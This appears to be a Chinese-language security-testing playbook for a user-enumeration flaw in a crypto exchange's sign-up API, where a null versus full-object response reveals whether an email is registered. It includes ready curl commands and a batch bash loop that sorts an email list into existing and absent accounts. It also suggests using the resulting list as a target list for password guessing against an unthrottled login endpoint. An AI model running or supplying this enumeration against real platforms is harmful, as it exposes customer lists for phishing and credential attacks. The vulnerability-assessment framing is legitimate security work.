# 交易所注册接口 result:null / 完整对象 = 账号存在性 oracle

## 适用面 / 前置
- 目标：自研交易平台 / 换汇所 JSON REST API，注册端点形如 `POST /api/<注册动作>`，body `{"email":"...","password":"..."}`
- 响应信封：`{"code":0,"result":<null | object>,"rid":"<trace-id>","success":true}`
- 零账号、零 Cookie、零 Authorization，端点匿名可达
- 待判定邮箱不需要真实可收信（一律用 `@example.com` / `@invalid.test`，避免向真人发信/建垃圾账号）
- 通道铁律：`curl --noproxy '*'` 直连（走 mitm 代理会改写 body → 全阴性假结论；部分站点经代理恒返 502）

## 三发定型（缺一发都不算定论）
1. **阳性基线**：用自己在目标上真实注册过的邮箱 → `result: null`
2. **阴性基线**：随机不存在邮箱 → `result` 为完整用户对象（含服务端生成的 `id`、`country`、`emailVerified`）
3. **频控取证**：对同一已存在邮箱连打 10 发 → 全部 200、无 429、无验证码、`time_total` 无递增

## 判据表
| 输入 | HTTP | 长度 | result | 判定 |
| --- | --- | --- | --- | --- |
| 已开户邮箱 | 200 | ≈110 B | `null` | 账号存在 |
| 未开户邮箱 | 200 | 317 B | `{...,"id":"<uuid>",...}` | 账号不存在（该站会顺带建号） |

- 只看 `result` 是否有值。`code` / `success` 在两态下恒为 `0` / `true`，**不能**当判据 —— 这是"不报错的静默差异"，前端不会提示，但验证者可直接分流。
- 快速判据：`curl -w '%{size_download}'` 拿 Content-Length 二态，或 `grep -c '"result":null'`，不必解析 JSON。
- 大小写变体（`X@Example.COM`）应归一化到同一结论；若不一致说明后端未做归一化，本身也是可用的旁路判据。

## 命令
```bash
H='https://i.<主域>'; U="$H/api/signUp"; J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" -X POST "$U" -H "$J" \
  -d '{"email":"<已开户邮箱>","password":"Test12345!"}'
# 200 / ≈110B {"code":0,"result":null,"rid":"...","success":true}

curl -sk --noproxy '*' -A "$UA" -X POST "$U" -H "$J" \
  -d '{"email":"nonexist-1@example.com","password":"Test12345!"}'
# 200 / 317B {"code":0,"result":{"country":"IE","custom":{"address":null,"city":null,
#  "country":null,"name":null},"defaultCoin":null,"email":"nonexist-1@example.com",
#  "emailVerified":false,"id":"<uuid>"},"success":true}
```

批量（单线程 + sleep，别打崩目标）：
```bash
while read -r M; do
  R=$(curl -sk --noproxy '*' -A "$UA" -X POST "$U" -H "$J" \
        -d "{\"email\":\"$M\",\"password\":\"Test12345!\"}")
  echo "$R" | grep -q '"result":null' && echo "EXISTS  $M" || echo "ABSENT  $M"
  sleep 1
done < emails.txt
```

## 稳定性取证（同一实站，两组各 3 次）
- 3 个全新邮箱各发 1 发 → 3/3 均 200 / 317B / result 为完整对象
- 同一批邮箱原样再发 1 发 → 3/3 均 200 / ≈110B / result 字面 null
- 组内零抖动、组间稳定可分；连续 6 次请求无验证码、无 429、无封禁
- 失败分支仍标 `success:true` / `code:0`，属静默差异而非报错，前端无感知

## 附带确认：对已存在邮箱重复注册是 no-op
对已存在账号再发一次同端点（换个新口令）→ 仍返回 `{"result":null,"success":true}`，随后 `POST /api/auth/signIn`：
- 原口令 → `{"code":0,"success":true}`
- 提交的新口令 → `{"code":500,"success":false}`

即「既不做幂等拒绝、也不做口令改写」，不产生账户接管副作用（这是它能当**纯净**枚举信道的原因），但也要单独验证，别默认所有实现都如此——**若重复注册会改写口令，这条就变成账户接管，判级完全不同**。

## 附带情报
- 返回的完整 user 对象直接回显 `id`（UUID）与 `email`，可直接用于后续针对性验证（登录/重置等）
- `emailVerified` 恒为 `false` ⇒ 注册不要求邮箱验证，账号一经注册即为可用状态

## 失败 / 证伪条件
- 同一邮箱连打出现 429 / 验证码 / 延迟线性增长 → 「无频控」不成立（枚举 oracle 本身可能仍成立）
- 已存在与未存在邮箱返回**结构一致**（都 null 或都返回对象）→ 无 oracle
- 全部请求 404 / 502 / 000 → 先怀疑通道：必须 `--noproxy '*'`，并与浏览器/前端实际调用的路径对齐（有的站注册在 `/api/v1/signUp`、`/api/auth/register`）
- 出现 `rid` 类 trace 头时可留一份作复现证据（不敏感）

## 危害边界（定级依据）
只泄露「某邮箱是否在本站开户」，不泄露余额、KYC 等级、身份信息、任何口令 → 通常 medium；但交易所/持牌 VASP 的客户名单本身属高敏数据，可支撑定向钓鱼、凭据复用验证、社工，且常与同站 `signIn` 的缺失频控叠加（实测该站登录端点错误口令 12 次仍全返 HTTP 200、无速率限制无锁定，可直接把本清单当在线口令验证的精确打击名单）。参考 OWASP WSTG-IDNT-04。